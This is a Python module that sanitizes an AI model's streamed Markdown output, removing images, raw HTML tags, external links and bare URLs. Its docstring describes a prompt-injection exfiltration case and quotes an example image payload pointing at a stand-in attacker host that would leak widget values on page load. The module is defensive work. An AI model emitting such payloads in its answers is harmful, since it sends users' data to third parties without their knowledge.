"""Streaming sanitizer for the model's Markdown (PR #1491 F3).

The sidebar renders the model's Markdown. A prompt-injected answer could
embed ``![x](https://attacker/?q=<widget values>)`` or ``<img src=...>``,
which the browser fetches without a click, or a link that leaks data on a
click. The sanitizer runs after :class:`llm.CitationRewriter` and:

* drops Markdown images (inline, reference and shortcut forms) entirely;
* drops raw HTML tags (``<img>``, ``<a>``, ``<iframe>`` ...); an autolink
  such as ``<https://x>`` keeps only its text;
* keeps an inline link only when its destination is same-origin (``/path``
  or ``#anchor``); any other link becomes its plain text;
* neutralises reference definitions (``[ref]: url``), so ``[text][ref]``
  never becomes a link;
* breaks bare-URL autolinks (``https://`` and ``www.``) with an invisible
  zero-width space, so they show as text.

Text is held back only while a construct may still be open (bounded by
``HOLD_LIMIT``); a construct that does not close in time is escaped with an
HTML entity, so later text can never complete it.
"""

from __future__ import annotations

import re

HOLD_LIMIT = 1_000
ZWSP = "\u200b"
_SPECIAL = re.compile(r"[!\[<]")
_TAG_START = re.compile(r"[A-Za-z/!?]")
_AUTOLINK = re.compile(
    r"^(?:[A-Za-z][A-Za-z0-9+.-]{1,31}:[^\s<>]*|[^\s<>@]+@[^\s<>@]+)$"
)
_SCHEME_SLASHES = re.compile(r":/(?=/)")
_WWW_DOT = re.compile(r"(?i)(?<=www)\.")
_SAFE_DEST = re.compile(r"^(?:#|/(?![/\\]))[^\s\\&]*$")


def _defang(text: str) -> str:
    """Break GFM bare-URL autolinks without changing what the reader sees."""
    text = _SCHEME_SLASHES.sub(":/" + ZWSP, text)
    return _WWW_DOT.sub(ZWSP + ".", text)


def _match(buf: str, start: int, open_ch: str, close_ch: str) -> int | None:
    """Index after the bracket that closes ``buf[start]``, or None (not yet)."""
    depth = 0
    i = start
    while i < len(buf):
        ch = buf[i]
        if ch == "\\":
            i += 2
            continue
        if ch == open_ch:
            depth += 1
        elif ch == close_ch:
            depth -= 1
            if depth == 0:
                return i + 1
        i += 1
    return None


def is_same_origin(dest: str) -> bool:
    """Return True for a relative link (``/path`` or ``#anchor``) only."""
    dest = dest.strip()
    if dest.startswith("<") and dest.endswith(">"):
        dest = dest[1:-1].strip()
    if dest.count('"') or dest.count("'"):  # a title follows the destination
        dest = dest.split(None, 1)[0] if dest.split() else ""
    return bool(_SAFE_DEST.match(dest))


def sanitize_markdown(text: str) -> str:
    """Sanitize a complete Markdown text (non-streaming)."""
    sanitizer = MarkdownSanitizer()
    return sanitizer.feed(text) + sanitizer.flush()


class MarkdownSanitizer:
    """Incremental sanitizer: ``feed`` deltas, then ``flush`` at the end."""

    def __init__(self) -> None:
        self._buf = ""
        self._tail = ""  # last characters emitted (already defanged)
        self.removed = 0  # images, tags and external links removed

    def feed(self, text: str) -> str:
        """Return the sanitized text that is safe to emit now."""
        self._buf += text
        return self._drain(final=False)

    def flush(self) -> str:
        """Return the rest at the end of the stream."""
        return self._drain(final=True)

    # -- internals -----------------------------------------------------------

    def _emit(self, out: list[str], piece: str) -> None:
        if not piece:
            return
        # Never let separately handled pieces join into "](", "]:", "][" or
        # "![" (a link, definition or image the parts were not).
        if (self._tail.endswith("]") and piece[0] in "([:") or (
            self._tail.endswith("!") and piece[0] == "["
        ):
            piece = ZWSP + piece
        joined = self._tail + piece
        fixed = _defang(joined)
        new = (
            fixed[len(self._tail) :] if fixed.startswith(self._tail) else _defang(piece)
        )
        out.append(new)
        self._tail = (self._tail + new)[-8:]

    def _drain(self, final: bool) -> str:
        buf = self._buf
        out: list[str] = []
        i = 0
        while i < len(buf):
            m = _SPECIAL.search(buf, i)
            if m is None:
                self._emit(out, buf[i:])
                i = len(buf)
                break
            j = m.start()
            self._emit(out, buf[i:j])
            i = j
            step = self._construct(buf, i, final, out)
            if step is None:  # hold the rest until more text arrives
                break
            i = step
        self._buf = buf[i:]
        return "".join(out)

    def _undecided(self, buf: str, i: int, final: bool) -> bool:
        """Return True when an open construct at ``i`` should wait for more text."""
        return not final and len(buf) - i <= HOLD_LIMIT

    def _construct(self, buf: str, i: int, final: bool, out: list[str]) -> int | None:
        """Handle the construct at ``buf[i]``; return the next index or None."""
        ch = buf[i]
        if ch == "<":
            return self._tag(buf, i, final, out)
        if ch == "!":
            if i + 1 >= len(buf):
                if final:
                    self._emit(out, "!")
                    return i + 1
                return None
            if buf[i + 1] != "[":
                self._emit(out, "!")
                return i + 1
            return self._image(buf, i, final, out)
        return self._link(buf, i, final, out)

    def _tag(self, buf: str, i: int, final: bool, out: list[str]) -> int | None:
        if i + 1 >= len(buf):
            if final:
                self._emit(out, "&lt;")
                return i + 1
            return None
        if not _TAG_START.match(buf[i + 1]):
            self._emit(out, "<")
            return i + 1
        end = buf.find(">", i)
        if end < 0:
            if self._undecided(buf, i, final):
                return None
            self._emit(out, "&lt;")
            return i + 1
        inner = buf[i + 1 : end]
        self.removed += 1
        if _AUTOLINK.match(inner):
            self._emit(out, inner)
        return end + 1

    def _image(self, buf: str, i: int, final: bool, out: list[str]) -> int | None:
        end = _match(buf, i + 1, "[", "]")
        if end is None:
            if self._undecided(buf, i, final):
                return None
            self._emit(out, "!&#91;")
            return i + 2
        if end >= len(buf) and not final:
            return None
        nxt = buf[end] if end < len(buf) else ""
        if nxt in "([" and nxt:
            close = ")" if nxt == "(" else "]"
            stop = _match(buf, end, nxt, close)
            if stop is None:
                if self._undecided(buf, i, final):
                    return None
                self._emit(out, "!&#91;")
                return i + 2
            end = stop
        self.removed += 1
        return end

    def _link(self, buf: str, i: int, final: bool, out: list[str]) -> int | None:
        end = _match(buf, i, "[", "]")
        if end is None:
            if self._undecided(buf, i, final):
                return None
            self._emit(out, "&#91;")
            return i + 1
        if end >= len(buf) and not final:
            return None
        nxt = buf[end] if end < len(buf) else ""
        if nxt == ":":  # reference definition: never let one exist
            self._emit(out, "&#91;")
            return i + 1
        if nxt != "(":  # plain brackets, e.g. a [1] citation
            self._emit(out, f"[{sanitize_markdown(buf[i + 1 : end - 1])}]")
            return end
        stop = _match(buf, end, "(", ")")
        if stop is None:
            if self._undecided(buf, i, final):
                return None
            self._emit(out, "&#91;")
            return i + 1
        inner = sanitize_markdown(buf[i + 1 : end - 1])
        dest = buf[end + 1 : stop - 1]
        if is_same_origin(dest):
            self._emit(out, f"[{inner}]({dest.strip()})")
        else:
            self.removed += 1
            self._emit(out, inner.replace("[", "&#91;").replace("]", "&#93;"))
        return stop
